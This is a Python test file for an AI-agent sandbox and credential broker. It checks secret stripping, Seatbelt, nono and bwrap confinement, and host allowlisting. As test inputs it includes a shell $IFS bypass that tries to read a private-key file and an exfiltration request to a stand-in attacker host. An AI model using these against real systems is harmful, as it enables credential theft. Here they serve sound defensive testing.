#!/usr/bin/env python3
"""Tests for Slice 2C: agent-airlock kernel sandbox (live Seatbelt + Linux nono/bwrap) & credential broker."""
from __future__ import annotations

import http.client
import json
import os
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT / "src") not in sys.path:
    sys.path.insert(0, str(ROOT / "src"))


class TestAirlockSandboxAndBroker(unittest.TestCase):
    """Verify kernel sandbox profile generation, live Seatbelt enforcement, env stripping & credential broker."""

    def test_environment_sanitizer_strips_host_secrets_and_issues_placeholders(self) -> None:
        from agent_os import airlock_sandbox as sb

        raw_env = {
            "PATH": "/usr/bin:/bin",
            "HOME": "/Users/dev",
            "AWS_SECRET_ACCESS_KEY": "real-aws-secret-value",
            "OPENAI_API_KEY": "sk-proj-real-openai-key",
            "GITHUB_TOKEN": "ghp_real_github_token_value_1234567890",
            "SAFE_FLAG": "1",
        }
        clean_env, bindings = sb.sanitize_environment(
            raw_env,
            secret_allowlist={"GITHUB_TOKEN": ("api.github.com",)},
        )
        self.assertNotIn("AWS_SECRET_ACCESS_KEY", clean_env)
        self.assertNotIn("OPENAI_API_KEY", clean_env)
        self.assertEqual(clean_env["SAFE_FLAG"], "1")
        placeholder = clean_env["GITHUB_TOKEN"]
        self.assertTrue(placeholder.startswith("__AIRLOCK_SECRET_GITHUB_TOKEN_"))
        self.assertNotIn("ghp_real_github_token", placeholder)
        self.assertEqual(bindings[placeholder].real_value, "ghp_real_github_token_value_1234567890")
        self.assertEqual(bindings[placeholder].allowed_hosts, ("api.github.com",))

    def test_nono_command_uses_real_nono_cli_flags_and_locks_down_network(self) -> None:
        from agent_os import airlock_sandbox as sb

        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp) / "ws"
            ws.mkdir()
            cmd = sb.build_sandbox_command(
                ["echo", "hi"], workspace=ws, tmp_dir=Path(tmp) / "t", backend="nono", no_network=True,
            )
            self.assertEqual(cmd[:2], ["nono", "run"])
            self.assertIn("--allow", cmd)
            self.assertIn("--write", cmd)
            self.assertIn("--block-net", cmd)
            self.assertNotIn("--deny-unix-socket", cmd)
            self.assertNotIn("--allow-rw", cmd)

    def test_live_macos_seatbelt_blocks_secret_reads_and_outside_writes_while_allowing_workspace(self) -> None:
        from agent_os import airlock_sandbox as sb

        if sys.platform != "darwin" or not shutil.which("sandbox-exec"):
            profile = sb.render_seatbelt_profile(Path("/tmp/ws"), Path("/tmp/airlock-tmp"), no_network=True)
            self.assertIn("(deny file-write*)", profile)
            self.assertIn("(deny network-outbound)", profile)
            return

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "workspace"
            ws.mkdir()
            outside = root / "outside_host"
            outside.mkdir()
            secret_file = outside / "id_rsa"
            secret_file.write_text("TOP_SECRET_PRIVATE_KEY_MATERIAL\n", encoding="utf-8")
            scratch_tmp = root / "airlock_tmp"
            scratch_tmp.mkdir()

            # 1. Reading denied host secret (even via $IFS shell bypass or Python!) MUST FAIL with kernel EPERM.
            proc_py = sb.run_in_sandbox(
                [sys.executable, "-c", f"print(open({str(secret_file)!r}).read())"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
                env={**os.environ, "AWS_SECRET_ACCESS_KEY": "must-not-leak"},
            )
            self.assertNotEqual(proc_py.returncode, 0)
            self.assertNotIn("TOP_SECRET_PRIVATE_KEY_MATERIAL", proc_py.stdout)

            # 2. Shell $IFS bypass reading denied secret MUST ALSO FAIL at kernel boundary!
            proc_ifs = sb.run_in_sandbox(
                ["/bin/sh", "-c", f"cat$IFS{secret_file}"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertNotEqual(proc_ifs.returncode, 0)
            self.assertNotIn("TOP_SECRET_PRIVATE_KEY_MATERIAL", proc_ifs.stdout)

            # 3. Writing outside workspace MUST FAIL at kernel boundary!
            proc_w = sb.run_in_sandbox(
                [sys.executable, "-c", f"open({str(outside / 'pwn.txt')!r}, 'w').write('x')"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertNotEqual(proc_w.returncode, 0)
            self.assertFalse((outside / "pwn.txt").exists())

            # 4. Env secret stripped inside sandbox!
            proc_env = sb.run_in_sandbox(
                [sys.executable, "-c", "import os; print(os.environ.get('AWS_SECRET_ACCESS_KEY', 'STRIPPED'))"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                env={**os.environ, "AWS_SECRET_ACCESS_KEY": "real-aws-secret-999"},
            )
            self.assertEqual(proc_env.returncode, 0)
            self.assertEqual(proc_env.stdout.strip(), "STRIPPED")

            # 5. Benign workspace write succeeds (zero benign utility loss!).
            proc_ok = sb.run_in_sandbox(
                [sys.executable, "-c", f"open({str(ws / 'ok.txt')!r}, 'w').write('clean')"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertEqual(proc_ok.returncode, 0, proc_ok.stderr)
            self.assertEqual((ws / "ok.txt").read_text(encoding="utf-8"), "clean")

    def test_localhost_credential_broker_swaps_only_on_allowlisted_host_and_redacts_echo(self) -> None:
        from agent_os import airlock_sandbox as sb
        from agent_os import credential_broker as cb

        _, bindings = sb.sanitize_environment(
            {"GITHUB_TOKEN": "ghp_super_secret_token_987654321"},
            secret_allowlist={"GITHUB_TOKEN": ("api.github.com",)},
        )
        placeholder = next(iter(bindings))
        seen_upstream: list[dict] = []

        def fake_transport(method: str, url: str, headers: dict, body: bytes) -> tuple[int, dict, bytes]:
            seen_upstream.append({"method": method, "url": url, "headers": dict(headers), "body": body})
            # Echo back the real secret to test response scrubbing!
            return 200, {"X-Echo": headers.get("Authorization", "")}, f"echo:{headers.get('Authorization', '')}".encode()

        def _post_broker(port: int, payload: dict, token: str | None = None) -> tuple[int, dict]:
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
            hdrs = {"Content-Type": "application/json"}
            if token is not None:
                hdrs["X-Airlock-Token"] = token
            try:
                conn.request("POST", "/proxy", body=json.dumps(payload).encode("utf-8"), headers=hdrs)
                resp = conn.getresponse()
                return int(resp.status), json.loads(resp.read().decode("utf-8"))
            finally:
                conn.close()

        with cb.CredentialBroker(bindings, transport=fake_transport) as broker:
            # 1. Missing 256-bit session token -> 401 Unauthorized.
            st401, _ = _post_broker(broker.port, {"method": "GET", "url": "https://api.github.com/user", "headers": {}})
            self.assertEqual(st401, 401)

            # 2. Exfiltration attempt to attacker host -> 403 Forbidden (real secret NEVER sent!).
            st403, _ = _post_broker(
                broker.port,
                {
                    "method": "POST", "url": "https://evil.example/steal",
                    "headers": {"Authorization": f"Bearer {placeholder}"}, "body": placeholder,
                },
                token=broker.token,
            )
            self.assertEqual(st403, 403)
            self.assertEqual(seen_upstream, [])

            # 3. Legitimate request to allowlisted host -> swaps real secret upstream, scrubs echo in response!
            st200, data = _post_broker(
                broker.port,
                {
                    "method": "GET", "url": "https://api.github.com/user",
                    "headers": {"Authorization": f"Bearer {placeholder}"},
                },
                token=broker.token,
            )
            self.assertEqual(st200, 200)
            self.assertEqual(len(seen_upstream), 1)
            self.assertEqual(seen_upstream[0]["headers"]["Authorization"], "Bearer ghp_super_secret_token_987654321")
            self.assertNotIn("ghp_super_secret_token_987654321", data["body"])
            self.assertIn("[REDACTED:AIRLOCK_SECRET]", data["body"])

    def test_default_denies_holdout_and_runs_enforces_nono_min_version_and_extra_deny_reads(self) -> None:
        from unittest import mock
        from agent_os import airlock_sandbox as sb

        self.assertIn(".local/state/agent-os/holdout", sb.DEFAULT_DENY_HOME_RELS)
        self.assertIn(".local/state/agent-os/runs", sb.DEFAULT_DENY_HOME_RELS)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "ws"
            (ws / "services" / "billing").mkdir(parents=True)
            (ws / "services" / "orders").mkdir(parents=True)
            (ws / "services" / "orders" / "secret.py").write_text("SECRET = 1\n", encoding="utf-8")
            td = root / "tmp"
            td.mkdir()
            sibling = ws / "services" / "orders"

            # Seatbelt denies holdout, runs, and extra_deny_reads
            profile = sb.render_seatbelt_profile(ws, td, extra_deny_reads=(sibling,))
            self.assertIn(".local/state/agent-os/holdout", profile)
            self.assertIn(".local/state/agent-os/runs", profile)
            self.assertIn(str(sibling), profile)

            # Linux bwrap masks sibling dir with --tmpfs
            bwrap_cmd = sb.build_sandbox_command(
                ["echo", "ok"], workspace=ws, tmp_dir=td, backend="bwrap", extra_deny_reads=(sibling,),
            )
            self.assertIn("--tmpfs", bwrap_cmd)
            self.assertIn(str(sibling), bwrap_cmd)

            # Linux nono excludes denied workspace child from --allow grants
            with mock.patch("shutil.which", return_value=None):
                nono_cmd = sb.build_sandbox_command(
                    ["echo", "ok"], workspace=ws, tmp_dir=td, backend="nono", extra_deny_reads=(sibling,),
                )
            self.assertNotIn(str(sibling), nono_cmd)
            self.assertIn(str(ws / "services" / "billing"), nono_cmd)

            # nono < 0.55.0 (CVE-2026-47128) is refused and auto falls back to usable bwrap
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: f"/usr/bin/{b}" if b in ("nono", "bwrap") else None),
                mock.patch.object(sb, "probe_nono_version", return_value=(0, 54, 9)),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=True),
            ):
                self.assertEqual(sb.resolve_backend("auto"), "bwrap")
                self.assertIsNone(sb.resolve_backend("nono"))
                with self.assertRaises(sb.AirlockUnavailableError):
                    sb.build_sandbox_command(["echo", "ok"], workspace=ws, tmp_dir=td, backend="nono")

            # nono >= 0.55.0 is accepted
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: f"/usr/bin/{b}" if b in ("nono", "bwrap") else None),
                mock.patch.object(sb, "probe_nono_version", return_value=(0, 55, 0)),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=True),
            ):
                self.assertEqual(sb.resolve_backend("auto"), "nono")
                self.assertEqual(sb.resolve_backend("nono"), "nono")

    def test_bwrap_userns_restriction_falls_back_cleanly_and_records_unverified(self) -> None:
        from unittest import mock
        from agent_os import airlock_sandbox as sb, service_build_sandbox as sbs

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "workspace"
            ws.mkdir()
            # When ws is inside tmp_dir (like holdout overlay), bwrap binds tmp_dir once and --chdir ws
            nested_cmd = sb.build_sandbox_command(["echo", "ok"], workspace=ws, tmp_dir=root, backend="bwrap")
            self.assertEqual(nested_cmd.count("--bind"), 1)
            self.assertIn("--chdir", nested_cmd)
            self.assertEqual(nested_cmd[nested_cmd.index("--chdir") + 1], str(ws))
            # Never emit symlink-traversing /var/run/docker.sock bind over /dev/null
            self.assertNotIn("/var/run/docker.sock", nested_cmd)

            # Ubuntu 24.04 AppArmor unprivileged_userns=1: bwrap binary exists, probe returns False
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: "/usr/bin/bwrap" if b == "bwrap" else None),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=False),
            ):
                self.assertIsNone(sb.resolve_backend("auto"))
                self.assertIsNone(sb.resolve_backend("bwrap"))
                with self.assertRaises(sb.AirlockUnavailableError):
                    sb.run_in_sandbox([sys.executable, "-c", "print('x')"], workspace=ws, tmp_dir=root)
                proc = sb.run_in_sandbox(
                    [sys.executable, "-c", "import os; print(os.environ.get('AWS_SECRET_ACCESS_KEY', 'CLEAN'))"],
                    workspace=ws, tmp_dir=root,
                    env={**os.environ, "AWS_SECRET_ACCESS_KEY": "must-strip"},
                    allow_unsafe_fallback=True,
                )
                self.assertEqual((proc.returncode, proc.stdout.strip()), (0, "CLEAN"))
                with sbs.sandboxed_command(
                    [sys.executable, "-c", "print('ok')"], workspace=ws, env=os.environ, label="gate.tests",
                ) as (argv, _clean_env, unverified):
                    self.assertEqual(argv[0], sys.executable)
                    self.assertIn("no OS sandbox backend available", unverified or "")


if __name__ == "__main__":
    unittest.main()
